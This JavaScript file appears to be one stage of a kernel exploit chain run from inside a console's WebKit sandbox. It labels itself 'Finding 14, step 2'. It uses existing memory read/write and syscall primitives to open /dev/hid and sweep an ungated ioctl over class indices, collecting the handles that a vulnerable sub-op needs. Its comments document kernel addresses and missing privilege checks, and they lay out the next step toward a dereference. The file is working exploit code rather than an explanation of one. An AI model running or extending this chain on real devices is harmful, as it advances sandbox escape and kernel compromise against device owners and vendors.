// Finding 14 — step 2: can the WebKit sandbox OPEN a hid handle? (NON-DESTRUCTIVE)
//
// Step 1 (hid_f14reach.js) confirmed: /dev/hid opens (fd 7); hid d_open auto-creates
// our per-process hid context UNGATED (0x808a4fe0 -> 0x80c74a30, no priv check); sub-op
// 2 is invokable and returned 0x803b0002 (handle-not-found) with no crash.
//
// The vulnerable sub-op 2 needs a TYPE-0 handle that is device-registered so its
// endpoint lookup (0x805b0a90) resolves. The type-0 handle-open is ioctl 0x800c4802
// (12-byte _IOW: [0]=class/flags, [4]=type, [8]=devid), handler 0x80c75070, and it is
// UNGATED in the dispatcher (siblings 0x80104874/75 gate via 0x80811680; this does not).
// 0x80c75070 allocates a 0x78 handle, inserts it into context+0xe8 via 0x80668500, and
// — ONLY when class index arg[0] (<0x18) has a live class in table 0x83e30978 —
// registers it into the device slot table via 0x805b0590. That registration is what a
// real HID device (e.g. a DualSense) provides and what makes sub-op 2 reach the deref.
//
// This probe sweeps class index 0..0x17 with type=0, devid=0, and reports the returned
// handle id (>=0) or hid error (0x803b00xx) per class. A returned handle id tells us the
// open path works; which class device-registers is then settled by step 3 (sub-op 2).
// 0x80c75070 bounds arg[0] and only derefs the class table when idx<0x18, so the sweep
// cannot fault. Handles are process-lifetime (<=0x18 type-0 slots); nothing is freed.
//
// Swap over payload.js, lint, reopen the User's Guide. Beacons: F14O / F14OPEN.

const F14O_SYS_OPEN = 0x5;
const F14O_SYS_IOCTL = 0x36;
const F14O_HOPEN = 0x800c4802; // type-N handle open
const F14O_NCLASS = 0x18; // class table is 0x18 entries

function f14o_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let f14o = null;

function poc_run() {
  const path = malloc(16);
  const nm = '/dev/hid';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const open = f14o_syscall(F14O_SYS_OPEN, [path, O_RDWR, 0]);
  open.socket = true; // forward fd into arg0 of every {fd:true} call

  const calls = [open];
  const cls = [];
  for (let c = 0; c < F14O_NCLASS; c++) {
    const arg = malloc(0x10);
    for (let i = 0; i < 0x10; i += 8) write64(arg + i, 0);
    write32(arg + 0x00, c); // class / flags index (arg[0])
    write32(arg + 0x04, 0); // type 0 (the sub-op-2 handle table, context+0xe8)
    write32(arg + 0x08, 0); // devid
    const call = f14o_syscall(F14O_SYS_IOCTL, [0, F14O_HOPEN, arg]);
    call.fd = true;
    calls.push(call);
    cls.push(c);
  }
  f14o = { open_slot: 1, first_slot: 2, cls };
  return calls;
}

function poc_main() {
  if (!f14o) {
    beacon('F14O', 'state missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const fd = slot(f14o.open_slot);
  beacon('F14O', `hid_open=${fd}`);
  flush_beacons();
  if (fd < 0) {
    beacon('F14O', 'VERDICT hid NOT openable — stop');
    flush_beacons();
    return;
  }

  const handles = [];
  for (let k = 0; k < f14o.cls.length; k++) {
    const ret = slot(f14o.first_slot + k);
    const c = f14o.cls[k];
    // a hid error is 0x803b00xx (as int32 that is a large negative ~ -2143...); a handle
    // id is a small-ish positive uint (type|slot<<24|gen<<16|...). Report raw hex.
    const u = ret >>> 0;
    beacon('F14OPEN', `class=${c} ret=0x${u.toString(16)} (int=${ret})`);
    if (ret >= 0) handles.push(`c${c}=0x${u.toString(16)}`);
    if ((k & 7) === 7) flush_beacons();
  }
  flush_beacons();
  beacon(
    'F14O',
    `VERDICT hid_open=${fd} opened_type0_handles=[${handles.join(' ')}] ` +
      `(any handle id => open path works; step 3 = sub-op 2 on a device-registered one)`,
  );
  flush_beacons();
}
